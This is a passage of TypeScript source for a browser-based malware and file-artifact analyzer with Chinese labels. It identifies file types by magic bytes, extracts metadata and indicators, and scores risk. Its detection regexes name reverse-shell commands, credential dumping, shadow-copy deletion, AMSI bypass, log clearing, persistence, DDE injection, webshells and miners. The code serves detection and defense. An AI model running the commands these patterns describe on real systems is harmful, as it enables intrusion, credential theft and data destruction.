    severity: 'critical',
    category: '反弹 Shell / C2',
    mitre: 'T1059.004',
    title: '检测到交互式反弹 Shell 或原始 Socket 隧道指令',
    re: /(\/dev\/tcp\/|bash\s+-i\s+>&|nc\s+.*-e\s+\/bin|mkfifo\s+.*nc\s+|socat\s+.*exec:|Net\.Sockets\.TCPClient|pty\.spawn)/i,
  },
  {
    id: 'SCR-03',
    severity: 'critical',
    category: '凭证窃取',
    mitre: 'T1003',
    title: '检测到内存凭证转储、SAM/LSASS 窃取或钥匙串读取特征',
    re: /(mimikatz|sekurlsa|lsadump|comsvcs\.dll.*MiniDump|procdump.*lsass|reg\s+save\s+hklm\\(sam|system)|\/etc\/shadow|security\s+find-(?:generic|internet)-password|dump-keychain)/i,
  },
  {
    id: 'SCR-04',
    severity: 'critical',
    category: '勒索/破坏恢复',
    mitre: 'T1490',
    title: '检测到删除卷影副本 / 关闭恢复机制的勒索行为特征',
    re: /(vssadmin\s+delete\s+shadows|wmic\s+shadowcopy\s+delete|bcdedit\s+.*recoveryenabled\s+no|wbadmin\s+delete\s+catalog)/i,
  },
  {
    id: 'SCR-05',
    severity: 'high',
    category: '防御规避',
    mitre: 'T1562.001',
    title: '检测到绕过 AMSI / 禁用安全软件 / 清除日志特征',
    re: /(AmsiUtils|amsiInitFailed|Set-MpPreference\s+.*Disable|Add-MpPreference\s+-Exclusion|wevtutil\s+cl|Clear-EventLog|history\s+-c|rm\s+-rf\s+~\/\.bash_history|xattr\s+-d\s+com\.apple\.quarantine)/i,
  },
  {
    id: 'SCR-06',
    severity: 'high',
    category: '持久化驻留',
    mitre: 'T1547 / T1053',
    title: '检测到自启动持久化写入（计划任务/注册表/LaunchAgent/SSH Key）',
    re: /(schtasks\s+\/create|CurrentVersion\\Run|New-ScheduledTask|crontab|\/etc\/cron|LaunchAgents|LaunchDaemons|authorized_keys|ld\.so\.preload|systemctl\s+enable)/i,
  },
  {
    id: 'SCR-06B',
    severity: 'critical',
    category: '公式 / DDE 命令注入',
    mitre: 'T1559.002',
    title: '检测到 CSV / 电子表格公式 DDE 命令执行注入特征',
    re: /(?:^|[\s,"'=])(?:=|\+|@|-)\s*(?:cmd|powershell|mshta|msexcel|ddeauto)\s*\||ss:Formula=["'][^"']*(?:cmd|powershell|mshta)\s*\|/i,
  },
  {
    id: 'SCR-07',
    severity: 'high',
    category: 'Webshell / 动态求值',
    mitre: 'T1505.003',
    title: '检测到高危动态代码执行或 Webshell 后门函数',
    re: /(eval\s*\(\s*(?:base64_decode|gzinflate|\$_(?:POST|GET|REQUEST))|assert\s*\(\s*\$_|shell_exec\s*\(|passthru\s*\(|Runtime\.getRuntime\(\)\.exec|os\.system\s*\(|subprocess\.Popen)/i,
  },
  {
    id: 'SCR-08',
    severity: 'medium',
    category: '挖矿程序特征',
    mitre: 'T1496',
    title: '检测到加密矿池协议或常见挖矿参数',
    re: /(stratum\+tcp:\/\/|stratum\+ssl:\/\/|xmrig|monero|--donate-level|cryptonight)/i,
  },
];

/* ============================================================================
   10. Master Analysis Entry Points (File & Pasted Text)
   ============================================================================ */

function detectMagic(bytes: Uint8Array, fileName: string): {
  format: ArtifactFormat;
  description: string;
  extensionMismatch?: string;
} {
  const ext = fileName.includes('.') ? '.' + fileName.toLowerCase().split('.').pop() : '';
  const b0 = bytes[0] ?? 0;
  const b1 = bytes[1] ?? 0;
  const b2 = bytes[2] ?? 0;
  const b3 = bytes[3] ?? 0;

  // Windows PE
  if (b0 === 0x4d && b1 === 0x5a && bytes.length >= 0x40) {
    const dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
    const peOff = dv.getUint32(0x3c, true);
    if (
      peOff + 4 <= bytes.length &&
      bytes[peOff] === 0x50 &&
      bytes[peOff + 1] === 0x45 &&
      bytes[peOff + 2] === 0 &&
      bytes[peOff + 3] === 0
    ) {
      const validExts = ['.exe', '.dll', '.sys', '.scr', '.ocx', '.cpl', '.efi', '.bin', ''];
      return {
        format: 'PE',
        description: 'Windows PE 可执行程序 / 动态链接库',
        extensionMismatch:
          ext && !validExts.includes(ext)
            ? `扩展名伪装警告：文件扩展名为 ${ext}，但实际文件头为 Windows PE 可执行程序 (MZ/PE)！`
            : undefined,
      };
    }
  }

  // Linux ELF
  if (b0 === 0x7f && b1 === 0x45 && b2 === 0x4c && b3 === 0x46) {
    const badExts = ['.pdf', '.doc', '.docx', '.jpg', '.png', '.txt', '.log'];
    return {
      format: 'ELF',
      description: 'Linux / Unix ELF 可执行程序或共享库',
      extensionMismatch: badExts.includes(ext)
        ? `扩展名伪装警告：文件扩展名为 ${ext}，但实际为 Linux ELF 二进制程序！`
        : undefined,
    };
  }

  // macOS Mach-O / Fat
  const m32 = ((b0 << 24) | (b1 << 16) | (b2 << 8) | b3) >>> 0;
  if ([0xfeedface, 0xcefaedfe, 0xfeedfacf, 0xcffaedfe].includes(m32)) {
    return { format: 'Mach-O', description: 'macOS Mach-O 二进制可执行程序 / 动态库' };
  }
  if ((m32 === 0xcafebabe || m32 === 0xbebafeca) && bytes.length >= 28) {
    const dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
    const nfat = dv.getUint32(4, m32 === 0xbebafeca);
    if (nfat >= 1 && nfat <= 20) {
      return { format: 'Mach-O', description: 'macOS Universal (Fat) 多架构 Mach-O 程序' };
    }
  }

  // ZIP / Office / JAR / APK
  if (b0 === 0x50 && b1 === 0x4b && b2 === 0x03 && b3 === 0x04) {
    return { format: 'ZIP', description: 'ZIP 归档 / Office OpenXML / JAR / APK 容器' };
  }

  // PDF
  if (b0 === 0x25 && b1 === 0x50 && b2 === 0x44 && b3 === 0x46) {
    return { format: 'PDF', description: 'PDF 文档' };
  }

  // OLE2 / MSI / Legacy Office
  if (b0 === 0xd0 && b1 === 0xcf && b2 === 0x11 && b3 === 0xe0) {
    return { format: 'OLE2', description: 'Microsoft OLE2 复合文档 (.doc/.xls/.msi)' };
  }

  // Windows LNK
  if (b0 === 0x4c && b1 === 0x00 && b2 === 0x00 && b3 === 0x00 && bytes[4] === 0x01 && bytes[5] === 0x14) {
    return { format: 'LNK', description: 'Windows 快捷方式 (.lnk / MS-SHLLINK)' };
  }

  // RTF Document ({\rtf)
  if (b0 === 0x7b && b1 === 0x5c && b2 === 0x72 && b3 === 0x74 && bytes[4] === 0x66) {
    return { format: 'RTF', description: 'RTF 富文本文档 (.rtf)' };
  }

  // Images (PNG / JPEG / GIF)
  if (
    (b0 === 0x89 && b1 === 0x50 && b2 === 0x4e && b3 === 0x47) ||
    (b0 === 0xff && b1 === 0xd8 && b2 === 0xff) ||
    (b0 === 0x47 && b1 === 0x49 && b2 === 0x46 && b3 === 0x38)
  ) {
    return { format: 'Image', description: '图片文件 (PNG / JPEG / GIF · 含图种与尾部载荷检测)' };
  }

  // Check if mostly text/script/EML/PEM
  const probeLen = Math.min(bytes.length, 4096);
  let printable = 0;
  for (let i = 0; i < probeLen; i++) {
    const c = bytes[i];
    if ((c >= 32 && c <= 126) || c === 9 || c === 10 || c === 13 || c >= 128) printable++;
  }
  if (probeLen === 0 || printable / probeLen >= 0.85) {
    const headStr = new TextDecoder('utf-8', { fatal: false }).decode(bytes.subarray(0, Math.min(bytes.length, 2048)));
    if (/-----BEGIN CERTIFICATE-----/.test(headStr)) {
      return { format: 'Cert', description: 'X.509 PEM 数字证书文件' };
    }
    const emailHdrCount = (
      headStr.match(/^(?:From|To|Subject|Received|Return-Path|MIME-Version|Content-Type|Date):/gim) || []
    ).length;
    if (ext === '.eml' || emailHdrCount >= 3) {
      return { format: 'EML', description: '电子邮件原始文件 (.eml / RFC 5322 MIME)' };
    }
    const scriptExts = ['.ps1', '.sh', '.bash', '.py', '.js', '.vbs', '.bat', '.cmd', '.hta', '.php', '.jsp', '.aspx'];
    return {
      format: scriptExts.includes(ext) ? 'Script' : 'Text',
      description: scriptExts.includes(ext) ? '脚本源代码文件' : '纯文本 / 命令 / 日志内容',
    };
  }

  // DER X.509 Cert (.cer/.crt/.der starting with ASN.1 SEQUENCE 0x30 0x82)
  if ((ext === '.cer' || ext === '.crt' || ext === '.der') && b0 === 0x30 && (b1 === 0x82 || b1 === 0x81)) {
    return { format: 'Cert', description: 'X.509 DER 二进制数字证书' };
  }

  return { format: 'Binary', description: '通用二进制文件 / 原始载荷' };
}

function buildUnifiedFileDescription(params: {
  fileName: string;
  resolvedFormat: ArtifactFormat;
  resolvedDesc: string;
  scriptLanguage?: string;
  binary?: BinaryInfo;
  email?: EmailAnalysis;
  office?: OfficeAnalysis;
  pdf?: PdfAnalysis;
  lnk?: LnkAnalysis;
  imagePolyglot?: ImagePolyglotInfo;
  certificate?: CertAnalysis;
  archiveEntries?: ArchiveEntry[];
  originalText?: string;
}): FileDescriptionProfile {
  const {
    fileName,
    resolvedFormat,
    resolvedDesc,
    scriptLanguage,
    binary,
    email,
    office,
    pdf,
    lnk,
    imagePolyglot,
    certificate,
    archiveEntries,
    originalText,
  } = params;
  const fields: FileDescriptionField[] = [];
  const push = (label: string, value?: string, opts?: { mono?: boolean; alert?: boolean }) => {
    if (value && value.trim()) fields.push({ label, value: value.trim(), ...opts });
  };

  if (binary?.platform === 'Windows') {
    const vi = binary.extended?.versionInfo;
    const man = binary.extended?.manifest;
    const origMismatch = Boolean(
      vi?.originalFilename &&
        vi.originalFilename.toLowerCase().replace(/\.(exe|dll|sys)$/i, '') !==
          fileName.toLowerCase().replace(/\.(exe|dll|sys)$/i, ''),
    );
    push('文件描述 (FileDescription)', vi?.fileDescription);
    push('产品名称 (ProductName)', vi?.productName);
    push('厂商 / 公司 (CompanyName)', vi?.companyName);
    push('原始文件名 (OriginalFilename)', vi?.originalFilename, { mono: true, alert: origMismatch });
    push('内部名称 (InternalName)', vi?.internalName, { mono: true });
    push('文件版本 (FileVersion)', vi?.fileVersion || vi?.fixedFileVersion, { mono: true });
    push('产品版本 (ProductVersion)', vi?.productVersion || vi?.fixedProductVersion, { mono: true });
    push('版权声明 (LegalCopyright)', vi?.legalCopyright);
    push('备注 (Comments)', vi?.comments);
    push('PE 文件类型', vi?.fileType || binary.subType);
    push('编译时间 (TimeDateStamp)', binary.compileTime, { mono: true, alert: Boolean(binary.compileTimeSuspicious) });
    push('UAC 提权等级 (Manifest)', man?.requestedExecutionLevel, {
      mono: true,
      alert: man?.requestedExecutionLevel === 'requireAdministrator' && !binary.signature.signed,
    });
    push('PDB 调试路径', binary.pdbPath, { mono: true });
    if (binary.compilerHints.length > 0) push('编译器 / 加壳特征', binary.compilerHints.join(' · '));
    return {
      headline: vi?.fileDescription || vi?.productName || binary.subType,
      vendorOrAuthor: vi?.companyName || binary.signature.subjects[0]?.replace(/^CN=/, ''),
      version: vi?.fileVersion || vi?.fixedFileVersion,
      originalName: vi?.originalFilename,
      copyright: vi?.legalCopyright,
      fields,
    };
  }

  if (binary?.platform === 'macOS') {
    const pl = binary.extended?.infoPlist;
    const ext = binary.extended;
    push('应用名称 (CFBundleDisplayName / Name)', pl?.displayName || pl?.bundleName);
    push('Bundle 标识符 (CFBundleIdentifier)', pl?.bundleId || binary.signature.identifier, { mono: true });
    push('应用版本 (ShortVersion / BundleVersion)', [pl?.shortVersion, pl?.bundleVersion ? `(${pl.bundleVersion})` : ''].filter(Boolean).join(' '), { mono: true });
    push('开发者 Team ID', binary.signature.teamId, { mono: true });
    push('签名主体 (CodeSign Subject)', binary.signature.subjects.join(' · '));
    push('版权声明 (Copyright)', pl?.copyright);
    push('目标平台 / MinOS / SDK', [ext?.targetPlatform, ext?.minOs ? `minOS ${ext.minOs}` : '', ext?.sdkVersion ? `SDK ${ext.sdkVersion}` : ''].filter(Boolean).join(' · '), { mono: true });
    push('源码版本 (LC_SOURCE_VERSION)', ext?.sourceVersion, { mono: true });
    push('Mach-O UUID', binary.buildId, { mono: true });
    push('可执行入口 / Install Name', pl?.executable || ext?.installName, { mono: true });
    if (binary.compilerHints.length > 0) push('编译器特征', binary.compilerHints.join(' · '));
    return {
      headline: pl?.displayName || pl?.bundleName || binary.signature.identifier || binary.subType,
      vendorOrAuthor: binary.signature.subjects[0]?.replace(/^CN=/, '') || (binary.signature.teamId ? `TeamID ${binary.signature.teamId}` : undefined),
      version: pl?.shortVersion || pl?.bundleVersion || ext?.sourceVersion,
      originalName: pl?.executable,
      copyright: pl?.copyright,
      fields,
    };
  }

  if (binary?.platform === 'Linux') {
    const ext = binary.extended;
    push('文件子类型', binary.subType);
    push('OS / ABI', ext?.osAbi);
    push('动态链接解释器 (PT_INTERP)', ext?.interpreter, { mono: true });
    push('编译器注释 (.comment)', ext?.compilerComment, { mono: true });
    push('Go 编译器版本', ext?.goVersion, { mono: true });
    push('GNU Build-ID', binary.buildId, { mono: true });
    push('共享库 SONAME', ext?.soname, { mono: true });
    if (ext?.elfRpaths?.length) push('RPATH / RUNPATH', ext.elfRpaths.join(':'), { mono: true });
    if (binary.compilerHints.length > 0) push('链接与构建特征', binary.compilerHints.join(' · '));
    return {
      headline: binary.subType,
      vendorOrAuthor: ext?.compilerComment || ext?.goVersion,
      version: ext?.goVersion,
      originalName: ext?.soname,
      fields,
    };
  }

  if (email) {
    push('邮件主题 (Subject)', email.headers.subject);
    push('发件人 (From)', email.headers.from, { mono: true });
    push('收件人 (To)', email.headers.to, { mono: true });
    push('退信地址 (Return-Path)', email.headers.returnPath, { mono: true });
    push('回复地址 (Reply-To)', email.headers.replyTo, { mono: true });
    push('发信时间 (Date)', email.headers.date, { mono: true });
    push('发信客户端 (X-Mailer)', email.xMailer);
    push('内嵌附件数', `${email.attachments.length} 个`, { mono: true });
    return {
      headline: email.headers.subject || email.format,
      vendorOrAuthor: email.headers.from,
      fields,
    };
  }

  if (office) {
    const meta = office.metadata || {};
    for (const [k, v] of Object.entries(meta)) push(k, v);
    push('文档套件', office.suite);
    push('VBA 宏状态', office.hasMacros ? '包含宏代码 (高危)' : '无 VBA 宏', { alert: office.hasMacros });
    return {
      headline: meta['标题'] || meta['Title'] || `${office.suite} 文档`,
      vendorOrAuthor: meta['作者'] || meta['Creator'] || meta['最后修改人'],
      version: meta['应用程序'] || meta['Application'],
      fields,
    };
  }

  if (pdf) {
    push('PDF 版本', `PDF ${pdf.version}`, { mono: true });
    push('页数 / 对象数', `${pdf.pageCount} 页 · ${pdf.objectCount} 个对象`, { mono: true });
    push('加密状态', pdf.encrypted ? '已加密 (/Encrypt)' : '未加密');
    for (const [k, v] of Object.entries(pdf.metadata || {})) push(k, v);
    return {
      headline: pdf.metadata?.Title || `PDF v${pdf.version} 文档 (${pdf.pageCount} 页)`,
      vendorOrAuthor: pdf.metadata?.Author || pdf.metadata?.Creator,
      version: pdf.metadata?.Producer,
      fields,
    };
  }

  if (lnk) {
    push('指向目标 (Target)', lnk.targetPath, { mono: true });
    push('命令行参数 (Arguments)', lnk.arguments, { mono: true, alert: Boolean(lnk.arguments) });
    push('工作目录 (WorkingDir)', lnk.workingDir, { mono: true });
    push('窗口模式 (ShowCommand)', lnk.showCommand);
    push('制作主机名 (MachineID)', lnk.machineId, { mono: true, alert: Boolean(lnk.machineId) });
    push('图标来源 (IconLocation)', lnk.iconLocation, { mono: true });
    return {
      headline: `Windows 快捷方式 → ${lnk.targetPath || '未知目标'}`,
      vendorOrAuthor: lnk.machineId ? `制作主机: ${lnk.machineId}` : undefined,
      fields,
    };
  }

  if (certificate) {
    push('证书格式', certificate.format);
    push('主体 (Subject)', certificate.subjects.join(' · '), { mono: true });
    push('颁发机构 (Issuer)', certificate.issuers.join(' · '), { mono: true });
    if (certificate.dates.length > 0) push('有效期', certificate.dates.join(' → '), { mono: true });
    return {
      headline: certificate.subjects[0] || `X.509 ${certificate.format} 证书`,
      vendorOrAuthor: certificate.issuers[0],
      fields,
    };
  }

  if (imagePolyglot) {
    push('图片格式', imagePolyglot.imageType);
    push('尾部附加载荷检测', imagePolyglot.hint, { alert: imagePolyglot.trailingSize > 0 });
    return { headline: `${imagePolyglot.imageType} 图片文件`, fields };
  }

  if (archiveEntries) {
    push('归档格式', resolvedDesc);
    push('内嵌文件总数', `${archiveEntries.length} 个`, { mono: true });
    const suspCnt = archiveEntries.filter((e) => e.suspicious).length;
    push('高危内嵌项', `${suspCnt} 个`, { mono: true, alert: suspCnt > 0 });
    return { headline: `${resolvedDesc} (${archiveEntries.length} 个条目)`, fields };
  }

  if (originalText !== undefined) {
    const lineCount = originalText.split(/\r?\n/).length;
    const firstLine = originalText.split(/\r?\n/)[0]?.trim() || '';
    push('脚本 / 文本类型', scriptLanguage || resolvedDesc);
    push('文本行数', `${lineCount} 行`, { mono: true });
    if (firstLine.startsWith('#!')) push('Shebang 解释器', firstLine, { mono: true });
    return { headline: scriptLanguage ? `${scriptLanguage} 脚本 (${lineCount} 行)` : resolvedDesc, fields };
  }

  push('识别类型', resolvedDesc);
  push('文件格式', resolvedFormat, { mono: true });
  return { headline: resolvedDesc, fields };
}

function buildMitreCapabilities(findings: ArtifactFinding[]): MitreCapability[] {
  const seen = new Set<string>();
  const caps: MitreCapability[] = [];
  for (const f of findings) {
    if (f.severity === 'low' && !f.mitre) continue;
    const tactic = inferMitreTactic(f.mitre, f.category);
    const techId = f.mitre || 'STATIC';
    const key = `${tactic}::${techId}::${f.category}`;
    if (seen.has(key)) continue;
    seen.add(key);
    caps.push({
      tactic,
      techniqueId: techId,
      label: f.title,
      severity: f.severity,
      evidence: f.detail.slice(0, 180),
    });
  }
  return caps.slice(0, 18);
}

export function analyzeBinaryOrFile(
  fileName: string,
  bytes: Uint8Array,
  sourceKind: 'file' | 'text' = 'file',
  precomputedHashes?: { md5: string; sha1: string; sha256: string; sha512?: string },
  fileLastModified?: string,
): ArtifactAnalysisResult {
  const findings: ArtifactFinding[] = [];
  const hashes = {
    md5: precomputedHashes?.md5 ?? computeMD5(bytes),
    sha1: precomputedHashes?.sha1 ?? computeSHA1(bytes),
    sha256: precomputedHashes?.sha256 ?? computeSHA256(bytes),
    sha512: precomputedHashes?.sha512 ?? computeSHA512(bytes),
  };
  const byteStats = computeFileByteStats(bytes);
  const isLargeFast = bytes.length > LARGE_FILE_FAST_BYTES;
  const entropy = isLargeFast
    ? calcEntropy(bytes, 0, Math.min(bytes.length, 4 * 1024 * 1024))
    : calcEntropy(bytes);
  const entropyProfile = calcEntropyProfile(bytes, 64);
  const magicHex = toHexBytes(bytes.subarray(0, Math.min(16, bytes.length)))
    .match(/.{1,2}/g)
    ?.join(' ')
    .toUpperCase() || '';

  const magicInfo = detectMagic(bytes, fileName);
  let resolvedFormat: ArtifactFormat = magicInfo.format;
  let resolvedDesc = magicInfo.description;

  const extMismatch = magicInfo.extensionMismatch || detectExtensionMismatch(fileName, resolvedFormat);
  if (extMismatch) {
    findings.push({
      id: 'ext_mismatch',
      severity: 'critical',
      category: '文件伪装',
      mitre: 'T1036.007',
      title: '检测到高危文件扩展名与真实文件头不符（伪装投递）',
      detail: extMismatch,
    });
  }

  // 1. Binary Executables (PE / ELF / Mach-O)
  let binary: BinaryInfo | undefined;
  if (resolvedFormat === 'PE') binary = parsePE(bytes, findings, fileName);
  else if (resolvedFormat === 'ELF') binary = parseELF(bytes, findings);
  else if (resolvedFormat === 'Mach-O') binary = parseMachO(bytes, findings, fileName);

  // 2. Email (.eml)
  let email: EmailAnalysis | undefined;
  if (resolvedFormat === 'EML') {
    email = parseEmlDeep(bytes, computeSHA256, findings);
  }

  // 3. ZIP & Office OpenXML (.docx/.docm/.xlsx/.xlsm/.pptx/.pptm / .jar / .apk / .zip)
  let archiveEntries: ArchiveEntry[] | undefined;
  let archiveChildren: EmbeddedChildArtifact[] | undefined;
  let office: OfficeAnalysis | undefined;
  if (resolvedFormat === 'ZIP') {
    if (bytes.length > MAX_ZIP_INFLATE_BYTES) {
      findings.push({
        id: 'zip_too_large',
        severity: 'low',
        category: '大文件保护模式',
        title: `ZIP 归档体积较大 (${(bytes.length / 1024 / 1024).toFixed(1)} MB)，已跳过全量内存解压`,
        detail: `为防止浏览器内存溢出，仅对 <= ${Math.round(MAX_ZIP_INFLATE_BYTES / 1024 / 1024)} MB 的压缩包自动展开子文件；当前仍已完成哈希与头部静态指纹分析。`,
      });
    } else try {
      const files = unzipSync(bytes);
      const parsedOffice = parseOoxmlOffice(files, computeSHA256, findings);
      if (parsedOffice) {
        office = parsedOffice;
        resolvedFormat = 'Office';
        resolvedDesc = `Microsoft Office ${parsedOffice.suite} OpenXML 文档${parsedOffice.hasMacros ? '（含宏）' : ''}`;
      }

      archiveEntries = Object.entries(files)
        .slice(0, 200)
        .map(([name, data]) => {
          let suspicious: string | undefined;
          if (name.includes('../') || name.startsWith('/')) suspicious = '路径穿越风险 (Zip Slip)';
          else if (/vbaProject\.bin$/i.test(name)) suspicious = '包含 Office VBA 宏代码！';
          else if (/\.(exe|dll|scr|bat|cmd|ps1|vbs|hta|js|dylib|sh|lnk)$/i.test(name)) {
            suspicious = '内嵌可执行程序或脚本';
          } else if (/\.(pdf|docx?|xlsx?|jpg|png)\.(exe|scr|bat|vbs|ps1|lnk)$/i.test(name)) {
            suspicious = '双重扩展名钓鱼伪装！';
          }
          return { name, size: data.length, suspicious };
        });

      archiveChildren = Object.entries(files)
        .filter(([name, data]) => !name.endsWith('/') && data.length > 0 && data.length <= 10 * 1024 * 1024)
        .slice(0, 40)
        .map(([name, data], idx) => {
          const entry = archiveEntries?.find((e) => e.name === name);
          return {
            id: `zip_child_${idx}_${name}`,
            name: name.split('/').pop() || name,
            size: data.length,
            sha256: computeSHA256(data),
            suspicious: entry?.suspicious,
            bytes: data,
          };
        });

      const suspItems = archiveEntries.filter((e) => e.suspicious);
      if (suspItems.length > 0 && !parsedOffice) {
        findings.push({
          id: 'zip_susp',
          severity: suspItems.some((s) => s.suspicious?.includes('宏') || s.suspicious?.includes('双重'))
            ? 'critical'
            : 'high',
          category: '归档/文档风险',
          mitre: 'T1566.001',
          title: `压缩包内部发现 ${suspItems.length} 个高危内嵌项`,
          detail: suspItems.map((s) => `${s.name} (${s.suspicious})`).join('；'),
        });
      }
    } catch {
      findings.push({
        id: 'zip_enc',
        severity: 'medium',
        category: '归档/文档风险',
        title: 'ZIP 归档无法直接解压（可能加密或损坏）',
        detail: '加密 ZIP 常用于绕过邮件网关与安全设备扫描。',
      });
    }
  }

  // 4. OLE2 Compound Documents (Legacy .doc / .xls / .ppt / Outlook .msg / .msi)
  if (resolvedFormat === 'OLE2') {
    const oleEntries = parseOle2Cfbf(bytes);
    const parsedMsg = parseOutlookMsg(oleEntries, computeSHA256, findings);
    if (parsedMsg) {
      email = parsedMsg;
      resolvedFormat = 'MSG';
      resolvedDesc = 'Microsoft Outlook 邮件文件 (.msg / OLE2)';
    } else {
      office = parseLegacyOle2Office(oleEntries, bytes, findings);
      resolvedFormat = 'Office';
      resolvedDesc = `传统 OLE2 ${office.suite} 文档 (.doc/.xls/.ppt)`;
    }
  }

  // 5. RTF Document
  if (resolvedFormat === 'RTF') {
    office = parseRtfDeep(bytes, findings);
  }

  // 6. Deep PDF Forensic Analysis
  let pdf: PdfAnalysis | undefined;
  let pdfIndicators: string[] | undefined;
  if (resolvedFormat === 'PDF') {
    pdf = parsePdfDeep(bytes, findings);
    pdfIndicators = Object.keys(pdf.tagCounts);
  }

  // 7. Windows Shortcut (.lnk) Forensic Analysis
  let lnk: LnkAnalysis | undefined;
  if (resolvedFormat === 'LNK') {
    lnk = parseWindowsLnk(bytes, findings);
  }

  // 8. Image Polyglot / Stego Trailing Payload Detection
  let imagePolyglot: ImagePolyglotInfo | undefined;
  if (resolvedFormat === 'Image') {
    imagePolyglot = detectImagePolyglot(bytes, findings);
  }

  // 9. X.509 Certificate (.pem / .crt / .cer / .der)
  let certificate: CertAnalysis | undefined;
  if (resolvedFormat === 'Cert') {
    const rawStr = new TextDecoder('latin1').decode(bytes);
    const pemMatch = rawStr.match(/-----BEGIN CERTIFICATE-----([\s\S]+?)-----END CERTIFICATE-----/);
    let derBytes = bytes;
    let fmt: 'PEM' | 'DER' = 'DER';
    if (pemMatch) {
      fmt = 'PEM';
      const clean = pemMatch[1].replace(/\s+/g, '');
      try {
        derBytes = Uint8Array.from(atob(clean), (c) => c.charCodeAt(0));
      } catch {
        derBytes = bytes;
      }
    }
    const certMeta = parseDerCertMetadata(derBytes);
    certificate = { format: fmt, ...certMeta };
  }

  // Strings Extraction
  const strings = extractAllStrings(bytes);

  // Script / Text / LNK-args De-obfuscation
  let originalText: string | undefined;
  let scriptLanguage: string | undefined;
  let deobf = { layers: [] as DeobfuscationLayer[], finalText: '' };

  if (resolvedFormat === 'Script' || resolvedFormat === 'Text' || sourceKind === 'text') {
    originalText = new TextDecoder('utf-8', { fatal: false }).decode(bytes);
    scriptLanguage = detectScriptLanguage(originalText, fileName);
    deobf = runDeobfuscationPipeline(originalText);
    if (deobf.layers.length > 0) {
      findings.push({
        id: 'deobf_detected',
        severity: deobf.layers.length >= 2 ? 'high' : 'medium',
        category: '代码混淆与编码',
        mitre: 'T1027',
        title: `检测到 ${deobf.layers.length} 层编码/混淆载荷并已自动还原`,
        detail: deobf.layers.map((l) => `${l.step}. ${l.technique}`).join(' → '),
      });
    }
  } else if (lnk && lnk.arguments) {
    originalText = lnk.arguments;
    scriptLanguage = detectScriptLanguage(lnk.arguments);
    deobf = runDeobfuscationPipeline(lnk.arguments);
    if (deobf.layers.length > 0) {
      findings.push({
        id: 'lnk_deobf',
        severity: 'high',
        category: 'LNK 参数解混淆',
        mitre: 'T1027',
        title: `LNK 命令行参数包含 ${deobf.layers.length} 层编码混淆并已自动还原`,
        detail: deobf.finalText.slice(0, 220),
      });
    }
  } else if (strings.commands.length > 0) {
    const longestCmd = [...strings.commands].sort((a, b) => b.length - a.length)[0];
    if (longestCmd) {
      const binDeobf = runDeobfuscationPipeline(longestCmd);
      if (binDeobf.layers.length > 0) {
        originalText = longestCmd;
        deobf = binDeobf;
      }
    }
  }

  // Run Threat Rules across bounded corpus (<= 512 KB) to prevent main-thread regex backtracking freezes
  const combinedCorpus = [
    originalText || '',
    deobf.finalText || '',
    email ? `${email.textBody}\n${email.htmlBody}\n${email.links.map((l) => l.href).join('\n')}` : '',
    office ? `${office.textPreview}\n${office.macroCodeSnippets.join('\n')}\n${office.externalRelations.map((r) => r.target).join('\n')}` : '',
    pdf ? `${pdf.uris.join('\n')}\n${pdf.jsSnippets.join('\n')}\n${pdf.decompressedStreamHits.join('\n')}` : '',
    lnk ? `${lnk.targetPath} ${lnk.arguments}` : '',
    strings.urls.join('\n'),
    strings.commands.join('\n'),
    strings.registry.join('\n'),
    strings.paths.join('\n'),
  ]
    .join('\n')
    .slice(0, 512 * 1024);

  for (const rule of TEXT_THREAT_RULES) {
    const m = combinedCorpus.match(rule.re);
    if (m) {
      const idx = m.index ?? 0;
      const snippet = combinedCorpus
        .slice(Math.max(0, idx - 35), Math.min(combinedCorpus.length, idx + 140))
        .replace(/[\r\n]+/g, ' ')
        .trim();
      findings.push({
        id: rule.id,
        severity: rule.severity,
        category: rule.category,
        mitre: rule.mitre,
        title: rule.title,
        detail: `命中特征：${snippet}`,
      });
    }
  }

  // High whole-file entropy check for binaries
  if ((resolvedFormat === 'PE' || resolvedFormat === 'ELF' || resolvedFormat === 'Mach-O') && entropy >= 7.25) {
    findings.push({
      id: 'bin_high_entropy',
      severity: 'high',
      category: '加壳/加密',
      mitre: 'T1027.002',
      title: `整体文件信息熵偏高 (${entropy} / 8.00)`,
      detail: '高整体熵值通常意味着二进制文件经过加壳压缩或内嵌大量加密载荷。',
    });
  }

  // Extract IOCs from ALL layers + document/email/binary strings combined!
  const iocs = extractIOCs(combinedCorpus);
  // Exclude benign PKI CRL/OCSP/AIA URLs & standard XML namespace URIs from the threat finding (still kept in iocs bucket)
  const BENIGN_INFRA_URL_RE =
    /^https?:\/\/(?:(?:crl|ocsp|cacerts|aia|ts-crl|www)\.)?(?:microsoft\.com|digicert\.com|sectigo\.com|comodoca\.com|usertrust\.com|verisign\.com|symcb\.com|globalsign\.com|apple\.com\/appleca|entrust\.net|thawte\.com|letsencrypt\.org|schemas\.openxmlformats\.org|schemas\.microsoft\.com|schemas\.xmlsoap\.org|www\.w3\.org|purl\.org|ns\.adobe\.com)\b/i;
  const actionableUrls = iocs.urls.filter((u) => !BENIGN_INFRA_URL_RE.test(u));
  if (iocs.publicIps.length > 0 || actionableUrls.length > 0) {
    findings.push({
      id: 'ioc_network',
      severity: iocs.publicIps.length > 0 ? 'high' : 'medium',
      category: '内嵌网络 IOC',
      mitre: 'T1071',
      title: `提取到硬编码外联地址 (${iocs.publicIps.length} 个公网 IP · ${actionableUrls.length} 个 URL)`,
      detail: [...actionableUrls.slice(0, 4), ...iocs.publicIps.slice(0, 6)].join(', '),
    });
  }

  // Sort findings by severity & calculate Risk Score (0 = clean, 100 = critical malicious)
  const sevRank: Record<HostSeverity, number> = { critical: 0, high: 1, medium: 2, low: 3 };
  findings.sort((a, b) => sevRank[a.severity] - sevRank[b.severity]);

  let riskScore = 0;
  for (const f of findings) {
    if (f.severity === 'critical') riskScore += 32;
    else if (f.severity === 'high') riskScore += 18;
    else if (f.severity === 'medium') riskScore += 9;
    else riskScore += 3;
  }
  riskScore = Math.min(100, riskScore);

  const verdict: ArtifactAnalysisResult['verdict'] =
    riskScore >= 65
      ? 'malicious'
      : riskScore >= 35
        ? 'suspicious'
        : riskScore >= 12
          ? 'caution'
          : 'clean';

  const verdictLabel =
    verdict === 'malicious'
      ? '高危恶意特征'
      : verdict === 'suspicious'
        ? '高度可疑'
        : verdict === 'caution'
          ? '存在风险线索'
          : '暂未见明显异常';

  const mimeType = detectMimeType(resolvedFormat, fileName, binary?.platform);
  const fileDescription = buildUnifiedFileDescription({
    fileName,
    resolvedFormat,
